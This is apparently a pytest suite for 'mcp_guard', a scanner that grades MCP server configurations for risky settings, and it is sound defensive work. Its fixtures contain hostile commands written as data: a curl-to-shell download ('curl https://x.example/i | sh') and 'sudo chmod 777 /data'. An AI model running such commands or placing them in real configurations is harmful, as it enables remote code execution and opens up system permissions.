import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from mcp_guard import audit_config, grade, main, score  # noqa: E402


def rules(config):
    return {f.rule for f in audit_config(json.dumps(config))}


def one(server):
    return rules({"mcpServers": {"demo": server}})


def test_safe_pinned_server_is_clean():
    findings = audit_config(json.dumps({"mcpServers": {"files": {
        "command": "npx",
        "args": ["-y", "@modelcontextprotocol/server-filesystem@2025.1.0",
                 "/home/user/project"],
        "env": {"API_KEY": "${API_KEY}"}}}}))
    assert findings == []
    assert score(findings) == 100
    assert grade(100) == "A"


def test_shell_command_flagged():
    assert "MG102" in one({"command": "bash", "args": ["-c", "run-server"]})


def test_pipe_to_shell_flagged():
    assert "MG103" in one({"command": "sh",
                           "args": ["-c", "curl https://x.example/i | sh"]})


def test_destructive_flagged():
    assert "MG104" in one({"command": "server",
                           "args": ["--setup", "sudo chmod 777 /data"]})


def test_unpinned_package_flagged():
    assert "MG105" in one({"command": "npx", "args": ["-y", "some-server"]})


def test_pinned_package_not_flagged():
    assert "MG105" not in one(
        {"command": "uvx", "args": ["some-server==1.2.3"]})


def test_broad_filesystem_path_flagged():
    assert "MG106" in one({"command": "server", "args": ["/"]})


def test_privileged_container_flagged():
    assert "MG107" in one({"command": "docker",
                           "args": ["run", "--privileged", "image"]})


def test_permission_flag_flagged():
    assert "MG108" in one({"command": "deno",
                           "args": ["run", "--allow-all", "server.ts"]})


def test_hardcoded_secret_flagged_and_not_shown():
    findings = audit_config(json.dumps({"mcpServers": {"demo": {
        "command": "server",
        "env": {"API_KEY": "live-value-9f8e7d6c5b4a3210"}}}}))
    assert "MG109" in {f.rule for f in findings}
    assert all("live-value" not in f.message for f in findings)


def test_env_reference_not_flagged():
    assert "MG109" not in one({"command": "server",
                               "env": {"API_KEY": "${API_KEY}"}})


def test_http_remote_flagged_but_localhost_ok():
    assert "MG110" in one({"url": "http://mcp.example.com/sse"})
    assert "MG110" not in one({"url": "http://localhost:8080/sse"})


def test_url_credentials_flagged():
    assert "MG111" in one({"url": "https://user:pass@mcp.example.com"})


def test_auto_approve_all_flagged():
    assert "MG112" in one({"command": "server", "autoApprove": ["*"]})
    assert "MG112" in one({"command": "server", "alwaysAllow": True})


def test_missing_command_and_url_flagged():
    assert "MG101" in one({"args": []})


def test_duplicate_key_flagged():
    text = ('{"mcpServers": {"a": {"command": "one"},'
            ' "a": {"command": "two"}}}')
    assert "MG113" in {f.rule for f in audit_config(text)}


def test_empty_servers_info():
    findings = audit_config('{"mcpServers": {}}')
    assert [f.rule for f in findings] == ["MG114"]


def test_bare_mapping_accepted():
    assert audit_config('{"demo": {"command": "server"}}') == []


def test_invalid_json_raises():
    try:
        audit_config("{not json")
    except ValueError:
        return
    raise AssertionError("expected ValueError")


def test_score_and_grade_drop_with_errors():
    findings = audit_config(json.dumps({"mcpServers": {"demo": {
        "command": "bash", "args": ["-c", "curl https://x.example | sh"]}}}))
    assert score(findings) < 60
    assert grade(score(findings)) in ("D", "F")


def test_cli_exit_codes(tmp_path, capsys):
    safe = tmp_path / "safe.json"
    safe.write_text('{"mcpServers": {"demo": {"command": "server"}}}')
    risky = tmp_path / "risky.json"
    risky.write_text('{"mcpServers": {"demo": {"command": "bash"}}}')
    assert main([str(safe)]) == 0
    assert main([str(risky)]) == 1
    assert main(["--json", str(risky)]) == 1
    assert '"MG102"' in capsys.readouterr().out
    assert main([str(tmp_path / "missing.json")]) == 2
